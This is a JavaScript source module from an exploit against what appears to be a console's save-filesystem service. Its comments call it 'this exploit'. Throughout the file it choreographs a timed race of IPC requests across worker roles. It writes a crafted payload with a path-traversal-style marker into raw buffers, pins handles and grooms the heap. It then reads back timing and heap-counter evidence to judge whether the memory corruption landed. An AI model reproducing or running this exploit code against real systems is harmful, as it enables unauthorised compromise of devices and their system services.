import coreRuntime from "../runtime.mjs";
import {DEFAULT_TRIGGER_DELAY_NS, MARKER_OFFSET, describeDose, isDoseComplete, learnPinCost} from "../config.mjs";

const READY_GATE_TIMEOUT_NS = 20000000n;

const {
    FRAME_SENTINEL,
    MCPY,
    SEND,
    SETB,
    SIGNAL,
    SLEEP,
    TICK,
    WAIT,
    allocPage,
    checkWindow,
    closeHandle,
    cmifReply,
    collectSpans,
    extractRoleTimings,
    frameArgSlot,
    prepPacket,
    qualifyOverlap,
    read32,
    read64,
    read8,
    readAllocationCounters,
    readFrameResult,
    roleSendCode,
    sendIPC,
    ticksToUs,
    write32,
    write64,
    write8,
    writeStr,
    writeXDesc
} = coreRuntime;

// ----- Wave planning and configuration -----

/*
 * The shipped shot geometry: ten launched roles around four rename guards, one path
 * fragment and the trigger. The lists are fixed, so the step table is spelled out per role;
 * slots 3, 4 and 5 are unused and stay empty in the array of thirteen slots.
 */
export const COPY_PIECE_COUNT = 2;
const MARKER_HEAD = [0x2F, 0x2E, 0x2E, 0x5C];
const HELD_ROLES = [6, 7, 8, 10, 11];
const GUARD_DELAYS = {7: 100000, 8: 150000, 10: 200000, 11: 250000};
/*
 * The copy wave starts W6 and W9 700 µs earlier than the original calibration (W6 at 300 µs,
 * W9 at 1 ms) while keeping their 700 µs stagger so the pre-release probe still sees the
 * canary's 0x600 chunk. The guards are gated on W9's release, so they start 700 µs earlier
 * against the unchanged bottleneck read (W1 at +300 µs): the copy margin gains 700 µs.
 *
 * The pin mini-wave runs W9 100 µs after W6 instead of the full-wave stagger. W6 is already
 * at 300 µs, so W9 starts at 400 µs: canaryEnd stays anchored to the commit's end while
 * pinEnd moves 700 µs earlier, adding that much slack to the pin window. Only the pin frame
 * carries the short stagger; the copy plans keep the full-wave stagger.
 */
const START_DELAYS = {0: 0, 1: 300000, 2: 350000, 6: 300000, 9: 1000000};

export const PIN_W9_START_DELAY_NS = 400000;
export const W9_START_DELAY_NS = START_DELAYS[9];

/** Patch the SLEEP argument of W9's first step in one raw wave frame. */
export function setW9StartDelay(waveData, delayNs) {
    const frame = waveData?.frames?.[9];

    if (!frame) {
        throw new Error("the W9 raw frame is missing");
    }

    write64(frameArgSlot(frame.frame, frame.count, 1, 0), BigInt(delayNs));
}

/** The launched role slots of every wave, in priority order. */
export function rolesForWave(config) {
    return config.workerRoles.slice();
}

/** Build the shipped worker plans: one call list per role, indexed by role slot. */
export function buildPlans(input) {
    const REQ = input.REQ;
    const clearPkt = input.clearPkt;
    const gates = input.gates;
    const pinPkt = input.pinPkt;
    const prePkt = input.prePkt;
    const roleHandles = input.roleHandles;
    const rootSession = input.rootSession;
    const triggerBuf = input.triggerBuf;
    const plans = new Array(13);
    const done = role => [SETB(gates.completedFlag, 1), SETB(gates.roleDoneFlags + BigInt(role), 1)];
    const send = role => [TICK(), SEND(REQ[role], roleHandles[role]), TICK()];
    const launch = role => [WAIT(gates.masterGate), SLEEP(START_DELAYS[role]), ...send(role), ...done(role)];

    /*
     * The bottleneck (1) signals its completion through its own gate pair, the release (9)
     * sends its three probes on the root session and releases the guard gate, and the
     * trigger (12) samples the abort flags before its send.
     */
    plans[0] = launch(0);
    plans[1] = [WAIT(gates.masterGate), SLEEP(START_DELAYS[1]), ...send(1),
        SETB(gates.bottleneckFinished, 1), SIGNAL(gates.bottleneckDoneGate)];
    plans[2] = launch(2);
    plans[6] = [WAIT(gates.masterGate), SLEEP(START_DELAYS[6]),
        SIGNAL(gates.heldReadyGate), ...send(6), ...done(6)];

    for (const role of [7, 8, 10, 11]) {
        const steps = [WAIT(gates.masterGate), WAIT(gates.groupReleasedGate), SLEEP(GUARD_DELAYS[role])];

        /* The last guard samples the bottleneck and raises the gate the trigger waits on. */
        if (role === 11) {
            steps.push(MCPY(gates.earlyHole, gates.bottleneckFinished, 4));
            steps.push(SIGNAL(gates.guardLaunchedGate));
        }

        const heldIndex = HELD_ROLES.indexOf(role);
        steps.push(SIGNAL(gates.heldReadyGate + BigInt(heldIndex * 4)));
        steps.push(...send(role), ...done(role));
        plans[role] = steps;
    }

    plans[9] = [WAIT(gates.masterGate), SLEEP(START_DELAYS[9]),
        TICK(), SEND(pinPkt, rootSession), TICK(),
        TICK(), SEND(clearPkt, rootSession), TICK(),
        TICK(), SEND(prePkt, rootSession), TICK(),
        ...send(9), SIGNAL(gates.groupReleasedGate)];

    const trigger = [WAIT(gates.masterGate), WAIT(gates.groupReleasedGate),
        WAIT(gates.guardLaunchedGate, READY_GATE_TIMEOUT_NS)];

    for (let heldIndex = 0; heldIndex < HELD_ROLES.length; heldIndex++) {
        trigger.push(WAIT(gates.heldReadyGate + BigInt(heldIndex * 4), READY_GATE_TIMEOUT_NS));
    }

    trigger.push(SLEEP(DEFAULT_TRIGGER_DELAY_NS));
    trigger.push(MCPY(gates.spacingDecision, gates.bottleneckFinished, 4));
    trigger.push(WAIT(gates.bottleneckDoneGate));
    trigger.push(MCPY(gates.sampledCompleted, gates.completedFlag, 4));
    trigger.push(MCPY(gates.sampledEarlyHole, gates.earlyHole, 4));
    trigger.push(MCPY(0n, gates.sampledCompleted, 4));
    trigger.push(MCPY(triggerBuf, gates.zeroByte, 0));
    trigger.push(MCPY(0n, gates.sampledEarlyHole, 4));
    trigger.push(MCPY(triggerBuf, gates.zeroByte, 0));
    trigger.push(MCPY(0n, gates.spacingDecision, 4));
    trigger.push(MCPY(triggerBuf, gates.zeroByte, 0));
    trigger.push(...send(12));
    plans[12] = trigger;

    return plans;
}

/**
 * Build the two payload pieces of one copy step. The trigger holds the first 0x800 bytes
 * (marker head included), the single path fragment holds the rest. The fixed PAYLOAD_BYTES
 * pads with inert 0x42 filler, so every step sends the same two pieces whatever the tail.
 */
export function buildCopyPayloadPieces(tailBytes, config) {
    const slotBytes = config.SLOT_SIZE;
    const payloadBytes = slotBytes * COPY_PIECE_COUNT;
    const maximumTail = payloadBytes - MARKER_OFFSET - 1;

    if (!Number.isInteger(slotBytes) || slotBytes <= 0 ||
        !Number.isSafeInteger(maximumTail) || maximumTail < 0 ||
        !Array.isArray(tailBytes) || tailBytes.length > maximumTail) {
        return {configured: false, error: "marker-out-of-range"};
    }

    var payload = new Array(payloadBytes);

    for (var i = 0; i < payloadBytes; i++) {
        payload[i] = 0x42;
    }

    for (var h = 0; h < MARKER_HEAD.length; h++) {
        payload[h] = MARKER_HEAD[h];
    }

    for (var t = 0; t < tailBytes.length; t++) {
        payload[MARKER_OFFSET + t] = tailBytes[t];
    }

    payload[MARKER_OFFSET + tailBytes.length] = 0;

    return {configured: true, pieces: [payload.slice(0, slotBytes), payload.slice(slotBytes)]};
}

/** Encode eight consecutive payload bytes as one little-endian 64-bit word. */
function payloadWordAt(bytes, offset) {
    let low = 0;
    let high = 0;

    for (let i = 0; i < 4; i++) {
        low |= bytes[offset + i] << (i * 8);
        high |= bytes[offset + 4 + i] << (i * 8);
    }

    return (BigInt(high >>> 0) << 32n) | BigInt(low >>> 0);
}

/**
 * Write one payload piece into its chunk buffer.
 *
 * Every write primitive crosses the JS/loader boundary once per call, so the piece goes out
 * as 64-bit words: a 0x800 slot costs 256 calls, not 2048. The tail that does not fill a
 * word stays on write8 so the write stops exactly at the end of the piece.
 */
function writePieceToBuffer(buffer, bytes) {
    let offset = 0;

    for (; offset + 8 <= bytes.length; offset += 8) {
        write64(buffer + BigInt(offset), payloadWordAt(bytes, offset));
    }

    for (; offset < bytes.length; offset++) {
        write8(buffer + BigInt(offset), BigInt(bytes[offset]));
    }
}

/** Lay one copy step's bytes into the trigger and the single fragment buffer. */
export function configurePayload(tailBytes, input) {
    const REQ = input.REQ;
    const fragmentBufs = input.fragmentBufs;
    const triggerBuf = input.triggerBuf;
    const payload = buildCopyPayloadPieces(tailBytes, input.config);

    if (!payload.configured) {
        return payload;
    }

    const pieces = payload.pieces;

    writePieceToBuffer(triggerBuf, pieces[0]);
    writePieceToBuffer(fragmentBufs[0], pieces[1]);
    writeXDesc(REQ[2], 8, fragmentBufs[0], pieces[1].length);

    return {configured: true};
}

/**
 * Check that both paths of a pair resolve as absent, so neither rename can land on
 * an existing entry. The diagnostics stay in the result and never reach the log.
 */
export function checkPathPairQuiet(path0, size0, path1, size1, input) {
    const savedHandle = input.savedHandle;
    var controlPkt = allocPage(0x2000);
    var p0 = allocPage(0x1000);
    var p1 = allocPage(0x1000);
    writeStr(p0, path0);
    writeStr(p1, path1);
    prepPacket(controlPkt, (4 | (2 << 16)) >>> 0, 8,
               [[32, 0x49434653], [40, 5]]);
    writeXDesc(controlPkt, 8, p0, size0, 0);
    writeXDesc(controlPkt, 16, p1, size1, 1);
    var transport = Number(sendIPC(savedHandle, controlPkt)) >>> 0;
    var result = transport === 0
        ? Number(cmifReply(controlPkt).result) >>> 0 : 0xFFFFFFFF;
    var ok = transport === 0 && result === 0x202;

    if (input.returnDiagnostics === true) {
        return {ok: ok, transport: transport, result: result};
    }

    return ok;
}

function snapshotRenamePathBuffers(pathBuffers) {
    if (!pathBuffers) {
        return null;
    }

    var names = ["guardSource", "guardDestination"];
    var snapshots = Object.create(null);
    for (var ni = 0; ni < names.length; ni++) {
        var name = names[ni];
        var spec = pathBuffers[name];

        if (!spec || spec.address == null || !Number.isFinite(spec.size)) {
            snapshots[name] = {available: false};
            continue;
        }

        var hash = 0x811C9DC5;
        var firstNul = -1;
        var firstDiff = null;
        for (var offset = 0; offset < spec.size; offset += 4) {
            var word = Number(read32(spec.address + BigInt(offset))) >>> 0;
            for (var byteIndex = 0; byteIndex < 4 &&
                offset + byteIndex < spec.size; byteIndex++) {
                var byte = (word >>> (byteIndex * 8)) & 0xFF;
                var absoluteIndex = offset + byteIndex;
                hash = Math.imul(hash ^ byte, 0x01000193) >>> 0;

                if (byte === 0 && firstNul < 0) {
                    firstNul = absoluteIndex;
                }

                var expectedByte = null;

                if (typeof spec.expected === "string") {
                    if (absoluteIndex < spec.expected.length) {
                        expectedByte = spec.expected.charCodeAt(absoluteIndex);
                    } else if (absoluteIndex === spec.expected.length &&
                        spec.expected.length < spec.size) {
                        expectedByte = 0;
                    }
                }

                if (expectedByte !== null && byte !== expectedByte &&
                    firstDiff === null) {
                    firstDiff = {offset: absoluteIndex,
                        expected: expectedByte, actual: byte};
                }
            }
        }
        snapshots[name] = {
            available: true,
            hash: hash >>> 0,
            size: spec.size,
            firstNul: firstNul,
            matchesExpected: firstDiff === null,
            firstDiff: firstDiff
        };
    }
    return snapshots;
}

function snapshotRenameDescriptors(REQ, pathBuffers) {
    if (!REQ || !pathBuffers) {
        return null;
    }

    var roles = [7, 8, 10, 11].map(function(role) {
        return {role: role, first: "guardSource", second: "guardDestination"};
    });
    var output = [];
    var allMatch = true;
    for (var ri = 0; ri < roles.length; ri++) {
        var role = roles[ri];
        var record = {role: role.role, descriptors: []};
        var names = [role.first, role.second];
        for (var di = 0; di < 2; di++) {
            var offset = 8 + di * 8;
            var word0 = Number(read32(REQ[role.role] + BigInt(offset))) >>> 0;
            var word1 = Number(read32(REQ[role.role] + BigInt(offset + 4))) >>> 0;
            var spec = pathBuffers[names[di]];
            var address = BigInt(word1) |
                (BigInt((word0 >>> 12) & 0xF) << 32n) |
                (BigInt((word0 >>> 6) & 0x7) << 36n);
            var expectedAddress = spec ? BigInt(spec.address) : null;
            var expectedWord0 = spec
                ? (((spec.size << 16) |
                    (Number((expectedAddress >> 36n) & 0x7n) << 6) |
                    (Number((expectedAddress >> 32n) & 0xFn) << 12) |
                    di) >>> 0)
                : null;
            var expectedWord1 = spec
                ? Number(expectedAddress & 0xFFFFFFFFn) >>> 0 : null;
            var descriptor = {
                word0: word0,
                word1: word1,
                index: word0 & 0x3F,
                size: word0 >>> 16,
                address: address,
                expectedIndex: di,
                expectedSize: spec ? spec.size : null,
                expectedAddress: expectedAddress,
                expectedWord0: expectedWord0,
                expectedWord1: expectedWord1
            };
            descriptor.matchesExpected = Boolean(spec &&
                word0 === expectedWord0 && word1 === expectedWord1);

            if (!descriptor.matchesExpected) {
                allMatch = false;
            }

            record.descriptors.push(descriptor);
        }
        output.push(record);
    }
    return {allMatch: allMatch, roles: output};
}

/**
 * Snapshot the rename buffers and descriptors before a wave sends. A later
 * comparison can then tell a write that landed from a packet that got trampled.
 */
export function captureRenameInputState(REQ, pathBuffers) {
    return {
        buffers: snapshotRenamePathBuffers(pathBuffers),
        descriptors: snapshotRenameDescriptors(REQ, pathBuffers)
    };
}

/** Ask the save filesystem for the canary entry, which must still be a file. */
export function queryCanaryHealth(input) {
    const canaryPath = input.canaryPath;
    const savedHandle = input.savedHandle;
    const setupPath = input.setupPath;
    const setupPkt = input.setupPkt;
    writeStr(setupPath, canaryPath);
    prepPacket(setupPkt, (4 | (1 << 16)) >>> 0, 8, []);
    writeXDesc(setupPkt, 8, setupPath, canaryPath.length + 1);
    write32(setupPkt + 0x10n, 0x49434653n);
    write32(setupPkt + 0x18n, 7n);
    var transport = Number(sendIPC(savedHandle, setupPkt)) >>> 0;

    if (transport !== 0) {
        return { transport: transport, result: 0xFFFFFFFF, type: -1 };
    }

    var reply = cmifReply(setupPkt);
    var type = reply.result === 0
        ? (Number(read32(setupPkt + BigInt(reply.data))) >>> 0) : -1;
    return { transport: transport, result: reply.result, type: type };
}

/**
 * Split a byte sequence into its nul-write steps, the unit the copy waves use to
 * grow the path one field at a time.
 */
export function nulWrites(desired) {
    var last = -1;
    for (var i = desired.length - 1; i >= 0; i--) {
        if (desired[i] !== 0) {
            last = i;
            break;
        }
    }

    if (last + 1 >= desired.length) {
        throw new Error("nulWrites: needs trailing zero");
    }

    var ends = [last + 1];
    for (var end = last; end >= 0; end--) {
        if (desired[end] === 0) {
            ends.push(end);
        }
    }
    return ends.map(function(end) {
        var bytes = [];
        for (var i = 0; i < end; i++) {
            bytes.push(desired[i] || 0x42);
        }
        return { end: end, bytes: bytes };
    });
}

// ----- Wave result analysis -----

/**
 * Read a joined wave back and decide every gate in one place.
 *
 * The order follows the evidence: overlap spans first, then the W9 support replies, then the
 * heap counters, then each role's result. The `checkWindow` call at the end turns that evidence
 * into named gates, so a rejection names the check that failed.
 *
 * Returns the gate verdict, the pin handle the next wave has to reuse, and the counter vectors
 * the timing fit reads.
 */
export function analyzeWave(wave, waveData, group, createPinThisWave, input) {
    const config = input.config;
    const REQ = input.REQ;
    const clearPkt = input.clearPkt;
    const clearSendIndex = input.clearSendIndex;
    const gates = input.gates;
    let pinFirstWaveQualified = input.pinFirstWaveQualified;
    let pinHandle = input.pinHandle;
    const pinPkt = input.pinPkt;
    const pinSendIndex = input.pinSendIndex;
    const pktBuf = input.pktBuf;
    const prePkt = input.prePkt;
    const preSendIndex = input.preSendIndex;
    const rootSession = input.rootSession;
    const sendIndices = input.sendIndices;
    const canaryPath = input.canaryPath;
    const savedHandle = input.savedHandle;
    const setupPath = input.setupPath;
    const setupPkt = input.setupPkt;
    var renameInputDiagnostics = null;

    if (input.renamePathBuffers && input.renameInputBefore) {
        var renameBufferAfter = snapshotRenamePathBuffers(input.renamePathBuffers);
        var renameBufferNames = ["guardSource", "guardDestination"];
        var changedRenameBuffers = [];
        var unexpectedRenameBuffers = [];
        for (var rbi = 0; rbi < renameBufferNames.length; rbi++) {
            var bufferName = renameBufferNames[rbi];
            var beforeBuffer = input.renameInputBefore.buffers?.[bufferName];
            var afterBuffer = renameBufferAfter?.[bufferName];

            if (!beforeBuffer?.available || !afterBuffer?.available) {
                unexpectedRenameBuffers.push(bufferName + ":unavailable");
                continue;
            }

            if (beforeBuffer.hash !== afterBuffer.hash) {
                changedRenameBuffers.push(bufferName);
            }

            if (!beforeBuffer.matchesExpected || !afterBuffer.matchesExpected) {
                var mismatch = !afterBuffer.matchesExpected
                    ? afterBuffer.firstDiff : beforeBuffer.firstDiff;
                unexpectedRenameBuffers.push(bufferName + "@" +
                    (mismatch ? mismatch.offset : "unknown"));
            }
        }
        var descriptorSnapshot = input.renameInputBefore.descriptors;
        renameInputDiagnostics = {
            before: input.renameInputBefore.buffers,
            after: renameBufferAfter,
            changedBuffers: changedRenameBuffers,
            unexpectedBuffers: unexpectedRenameBuffers,
            descriptors: descriptorSnapshot,
            descriptorsOk: Boolean(descriptorSnapshot?.allMatch),
            buffersUnchanged: changedRenameBuffers.length === 0,
            buffersMatchExpected: unexpectedRenameBuffers.length === 0
        };
    }

    var canonicalResultCode = function(result) {
        var raw = Number(result) >>> 0;
        return raw === 0xFFFFFFFF ? raw : raw & 0x3FFFFF;
    };
    var spans = collectSpans(waveData.frames, sendIndices, config.roleLabels);
    var trigSpan = null;
    for (var si = 0; si < spans.length; si++) {
        if (spans[si].name === "trigger") {
            trigSpan = spans[si];
        }
    }
    var overlap = qualifyOverlap(spans, trigSpan, config.overlapRoles,
                                 config.throughRoles, config.heldRoles);
    var roleTimings = extractRoleTimings(spans, trigSpan);
    /*
     * The dose is what the guards held at the copy, not what the config asked for: a guard that
     * queued late or finished early under-delivers without failing any other gate.
     */
    var guardLabelList = config.GUARD_ROLES.map(function(role) {
        return config.roleLabels[role];
    });
    var dose = describeDose({roleTimings: roleTimings, guardLabels: guardLabelList});

    var scv = Number(read32(gates.sampledCompleted)) >>> 0;
    var sev = Number(read32(gates.sampledEarlyHole)) >>> 0;
    var ssv = Number(read32(gates.spacingDecision)) >>> 0;
    var triggerAborted = scv !== 0 || sev !== 0 || ssv !== 0;

    var protectedDone = config.protectedRoles.filter(function(role) {
        return Number(read8(gates.roleDoneFlags + BigInt(role))) !== 0;
    }).length;

    var pinSent = roleSendCode(waveData.frames, 9, pinSendIndex) === 0;
    var pinReply;

    if (pinSent) {
        pinReply = cmifReply(pinPkt);
    } else {
        pinReply = { result: 0xFFFFFFFF, moves: [], copies: [] };
    }

    var pinShapeOk = pinReply.result === 0 && (!createPinThisWave ||
        (pinReply.copies.length === 0 && pinReply.moves.length === 1));

    if (createPinThisWave && pinShapeOk) {
        pinHandle = pinReply.moves[0];
    }

    if (createPinThisWave && !pinShapeOk) {
        for (var ph = 0; ph < pinReply.moves.length; ph++) {
            closeHandle(pinReply.moves[ph]);
        }
        for (var ph = 0; ph < pinReply.copies.length; ph++) {
            closeHandle(pinReply.copies[ph]);
        }
    }

    var clearReply;

    if (roleSendCode(waveData.frames, 9, clearSendIndex) === 0) {
        clearReply = cmifReply(clearPkt);
    } else {
        clearReply = { result: 0xFFFFFFFF };
    }

    var preReply;

    if (roleSendCode(waveData.frames, 9, preSendIndex) === 0) {
        preReply = cmifReply(prePkt);
    } else {
        preReply = { result: 0xFFFFFFFF };
    }

    var preStats = null;

    if (preReply.result === 0) {
        preStats = [];
        for (var pi = 0; pi < 16; pi++) {
            preStats.push(Number(read64(prePkt + BigInt(preReply.data + pi * 8))));
        }
    }

    var afterStats = readAllocationCounters(rootSession, pktBuf);
    var preReleaseUsed = group.held && preStats
        ? group.held[5] - preStats[5] : null;
    var preProbeStart = preSendIndex > 0
        ? readFrameResult(waveData.frames[9].frame, preSendIndex - 1)
        : FRAME_SENTINEL;
    var preProbeEnd = preSendIndex >= 0
        ? readFrameResult(waveData.frames[9].frame, preSendIndex + 1)
        : FRAME_SENTINEL;
    var preProbeTimingMeasured = preProbeStart !== FRAME_SENTINEL &&
        preProbeEnd !== FRAME_SENTINEL;
    var preProbeTiming = {
        startOffsetUs: preProbeTimingMeasured && trigSpan
            ? ticksToUs(preProbeStart - trigSpan.start) : null,
        durationUs: preProbeTimingMeasured
            ? ticksToUs(preProbeEnd - preProbeStart) : null
    };

    /*
     * W9 sends pin/clear/pre inside the race window, so their round trips sample the
     * server load at the critical moment. The TICK steps around each SEND already store
     * the timestamps, and this only reads them back.
     */
    var probeDurationUs = function(sendIndex) {
        if (sendIndex < 0) {
            return null;
        }

        var start = readFrameResult(waveData.frames[9].frame, sendIndex - 1);
        var end = readFrameResult(waveData.frames[9].frame, sendIndex + 1);

        if (start === FRAME_SENTINEL || end === FRAME_SENTINEL) {
            return null;
        }

        return ticksToUs(end - start);
    };
    var pinPersistentBytes = createPinThisWave && afterStats && group.before
        ? group.before[5] - afterStats[5] : null;

    /*
     * The pin-cost gate cannot stay a comparison against the file: on a build whose pin costs
     * another size, the configured figure is wrong from the first wave and every wave would be
     * rejected on a number the run measures but can never match. The rule (two identical readings,
     * then locked) lives in config.mjs so it can be tested without a console.
     */
    var pinCostPrior = config.PINNING_ALLOCATION_BYTES;
    var pinCost = createPinThisWave
        ? learnPinCost(config, pinPersistentBytes)
        : {ok: true, learned: false, pending: false};
    var pinCostOk = pinCost.ok === true;
    var pinCostLearned = pinCost.learned === true;
    var pinCostPending = pinCost.pending === true;

    var restored = Boolean(afterStats && group.before &&
        Math.abs(afterStats[5] +
            (createPinThisWave ? config.PINNING_ALLOCATION_BYTES : 0) -
            group.before[5]) <= config.HEAP_JITTER_BYTES);

    var sendCodes = [];
    for (var ci = 0; ci < sendIndices.length; ci++) {
        sendCodes.push(roleSendCode(waveData.frames, ci, sendIndices[ci]));
    }
    var transportOk = sendCodes.filter(function(c) {
        return c === 0;
    }).length;
    var resultAt = function(index) {
        if (sendCodes[index] !== 0) {
            return 0xFFFFFFFF;
        }

        return Number(cmifReply(REQ[index]).result) >>> 0;
    };
    var typeAt = function(index, result) {
        if (result !== 0 || sendCodes[index] !== 0) {
            return -1;
        }

        var reply = cmifReply(REQ[index]);
        return Number(read32(REQ[index] + BigInt(reply.data))) >>> 0;
    };

    var commitResult = resultAt(0);
    var readResult = resultAt(1);
    /* The tail gate reads the roles that carry a path piece; the guards answer a rename. */
    var tailResults = config.FRAGMENT_ROLES.map(resultAt);
    var canaryResult = resultAt(6);
    var canaryType = typeAt(6, canaryResult);
    var triggerResult = resultAt(12);
    var guardRoles = config.GUARD_ROLES;
    var guardResults = guardRoles.map(resultAt);
    var health = queryCanaryHealth({canaryPath, savedHandle, setupPath, setupPkt});

    var canaryStart = readFrameResult(waveData.frames[6].frame, sendIndices[6] - 1);
    var canaryEnd = readFrameResult(waveData.frames[6].frame, sendIndices[6] + 1);
    var pinStart = readFrameResult(waveData.frames[9].frame, pinSendIndex - 1);
    var pinEnd = readFrameResult(waveData.frames[9].frame, pinSendIndex + 1);
    var pinWindowMeasured = createPinThisWave &&
        canaryStart !== FRAME_SENTINEL && canaryEnd !== FRAME_SENTINEL &&
        pinStart !== FRAME_SENTINEL && pinEnd !== FRAME_SENTINEL;
    var pinWindowOk = pinWindowMeasured &&
        canaryStart < pinStart && pinEnd < canaryEnd;
    var pinStartOffsetUs = pinWindowMeasured
        ? ticksToUs(pinStart - canaryStart) : null;
    var pinEndMarginUs = pinWindowMeasured
        ? ticksToUs(canaryEnd - pinEnd) : null;

    /*
     * The bottleneck read is the other span a pin can be measured against. The gate below
     * still uses the canary, because shortening the canary path would shorten the window the
     * pin has to fit inside. This figure is measurement only, so the logs can say whether
     * the two references agree before either one moves.
     */
    var bottleneckIndex = sendIndices[1];
    var bottleneckStart = bottleneckIndex >= 0
        ? readFrameResult(waveData.frames[1].frame, bottleneckIndex - 1) : FRAME_SENTINEL;
    var bottleneckEnd = bottleneckIndex >= 0
        ? readFrameResult(waveData.frames[1].frame, bottleneckIndex + 1) : FRAME_SENTINEL;
    var bottleneckWindowMeasured = createPinThisWave &&
        bottleneckStart !== FRAME_SENTINEL && bottleneckEnd !== FRAME_SENTINEL &&
        pinStart !== FRAME_SENTINEL && pinEnd !== FRAME_SENTINEL;
    var bottleneckWindowOk = bottleneckWindowMeasured &&
        bottleneckStart < pinStart && pinEnd < bottleneckEnd;
    var bottleneckStartOffsetUs = bottleneckWindowMeasured
        ? ticksToUs(pinStart - bottleneckStart) : null;
    var bottleneckEndMarginUs = bottleneckWindowMeasured
        ? ticksToUs(bottleneckEnd - pinEnd) : null;

    if (createPinThisWave) {
        pinFirstWaveQualified = pinShapeOk && pinWindowOk && pinCostOk && restored;
    }

    var changedPaths = [];

    if (canaryResult !== 0 || canaryType !== 1) {
        changedPaths.push("canary");
    }

    for (var gi = 0; gi < guardResults.length; gi++) {
        if (canonicalResultCode(guardResults[gi]) !== 0x202) {
            changedPaths.push(config.roleLabels[guardRoles[gi]]);
        }
    }

    var tailsExpected = tailResults.every(function(r) {
        return r !== 0xFFFFFFFF && (r & 0x3FFFFF) === 0x00320002;
    });
    var reservationExpected = group.reserved === 59 &&
        group.failures.length === 0 && group.outer !== 0;
    var releaseWasSent = sendCodes[9] === 0;
    var pathsExpected = guardResults.every(function(r) {
        return canonicalResultCode(r) === 0x202;
    });

    var postCanaryHealthy = health.transport === 0 &&
        health.result === 0 && health.type === 1;
    var triggerCanonical = triggerResult & 0x3FFFFF;

    var expectedWorkers = config.WORKER_COUNT;

    var wc = checkWindow({
        reservation: reservationExpected,
        "workers-done": wave.done === expectedWorkers,
        transport: transportOk === expectedWorkers,
        "workers-join": wave.joined === expectedWorkers,
        "protected": protectedDone === config.protectedRoles.length,
        "release-sent": releaseWasSent,
        signal: Number(wave.signalResult) === 0,
        "trig-span": Boolean(trigSpan),
        "shape": overlap.shapeCount === config.OVERLAP_COUNT,
        "dose": isDoseComplete(dose),
        /* The margin answers "is the guard still in flight when the bottleneck returns". */
        "margin>=300": overlap.receiveMarginUs !== null &&
            overlap.receiveMarginUs >= 300,
        "no-abort": !triggerAborted,
        tails: tailsExpected,
        commit: commitResult === 0,
        read: readResult === 0,
        paths: pathsExpected,
        "pin-shape": pinShapeOk,
        "clear-ok": clearReply.result === 0,
        "pre-ok": preReply.result === 0,
        "heap-restore": restored,
        "pin-cost": pinCostOk,
        "pin-window": !createPinThisWave || pinWindowOk,
        "pin-1st": pinFirstWaveQualified,
        "pre-release": preReleaseUsed !== null &&
            preReleaseUsed >= config.WINDOW_MINIMUM_CACHE_HELD
    });
    return {
        shape: overlap.shapeCount,
        shapeMissing: overlap.shapeMissing.slice(),
        margin: overlap.receiveMarginUs !== null
            ? overlap.receiveMarginUs.toFixed(0) : null,
        /*
         * The unclamped figure and the slot it came from. An unmeasured margin is a measurement
         * hole, and the raw value says which: a minute-long figure means a stale slot, while a
         * small negative one means the tightest guard simply started last.
         */
        marginUsRaw: overlap.marginUsRaw !== undefined
            ? overlap.marginUsRaw : overlap.receiveMarginUs,
        marginSpan: overlap.marginSpan || null,
        marginSlackUs: overlap.receiveMarginUs !== null
            ? overlap.receiveMarginUs - 300 : null,
        preReleaseSlackBytes: preReleaseUsed !== null
            ? preReleaseUsed - config.WINDOW_MINIMUM_CACHE_HELD : null,
        window: wc.ok,
        rejections: wc.rejections,
        sendCodes: sendCodes,
        cacheCounter5: {
            before: group.before ? group.before[5] : null,
            held: group.held ? group.held[5] : null,
            pre: preStats ? preStats[5] : null,
            after: afterStats ? afterStats[5] : null
        },

        /*
         * The full 16-field MemoryReportInfo vectors. Peaks clear on read, so each
         * window describes after the fact what happened inside it.
         *
         * Field map: 0-2 pooled buffer (Commit pressure), 3-4 and 9 buffer manager
         * (content cache), 5 exp heap, 6 and 10 buffer pool, 7-8 patrol read
         * (background activity), 11 async pooled failures.
         */
        counterVector: {
            before: group.before || null,
            held: group.held || null,
            pre: preStats,
            after: afterStats
        },
        w9Probes: {
            pinUs: probeDurationUs(pinSendIndex),
            clearUs: probeDurationUs(clearSendIndex),
            preUs: probeDurationUs(preSendIndex)
        },
        preProbeTiming: preProbeTiming,
        commitResult: commitResult,
        readResult: readResult,
        tailResults: tailResults,
        roleTimings: roleTimings,
        dose: dose,
        canaryType: canaryType,
        canaryResult: canaryResult,
        postCanaryHealth: {
            transport: health.transport,
            result: health.result,
            type: health.type,
            healthy: postCanaryHealthy
        },
        guardSamples: {
            completed: scv,
            earlyHole: sev,
            spacing: ssv
        },
        /* Keyed by the guard labels, so every rename slot reports under its own name. */
        pathReplyResults: guardRoles.reduce(function (out, role, index) {
            out[config.roleLabels[role]] = guardResults[index];
            return out;
        }, {}),
        renameInputDiagnostics: renameInputDiagnostics,
        pinDiagnostics: {
            created: createPinThisWave,
            result: pinReply.result,
            moves: pinReply.moves.length,
            copies: pinReply.copies.length,
            persistentBytes: pinPersistentBytes,
            expectedBytes: config.PINNING_ALLOCATION_BYTES,
            priorBytes: pinCostPrior,
            learned: pinCostLearned,
            pending: pinCostPending,
            locked: config.PINNING_COST_LOCKED === true,
            shapeOk: pinShapeOk,
            costOk: pinCostOk,
            windowMeasured: pinWindowMeasured,
            windowOk: pinWindowOk,
            bottleneckWindowMeasured: bottleneckWindowMeasured,
            bottleneckWindowOk: bottleneckWindowOk,
            bottleneckStartOffsetUs: bottleneckStartOffsetUs,
            bottleneckEndMarginUs: bottleneckEndMarginUs,
            startOffsetUs: pinStartOffsetUs,
            endMarginUs: pinEndMarginUs,
            restored: restored
        },
        changedPaths: changedPaths,
        /*
         * The canary is a scratch path this exploit corrupts on purpose, and the filler covers
         * everything between the write base and the copy position, so any CacheEntry type field
         * in that span flips it. A flip is therefore a diagnostic about the span, not a hazard:
         * `blockingPaths` keeps only the paths a wave must leave alone.
         */
        canaryTypeChanged: canaryResult === 0 && canaryType !== 1,
        canaryReadFailed: canaryResult !== 0,
        canaryFlipped: canaryResult !== 0 || canaryType !== 1,
        blockingPaths: changedPaths.filter(function(name) {
            return name !== "canary";
        }),
        preReleaseUsed: preReleaseUsed,
        triggerAborted: triggerAborted,
        triggerResult: triggerResult,
        triggerCanonical: triggerCanonical,
        canaryRedirect: canaryResult === 0 && canaryType === 0 &&
            changedPaths.length === 1 && changedPaths[0] === "canary",
        pinHandle: pinHandle,
        pinFirstWaveQualified: pinFirstWaveQualified
    };
}

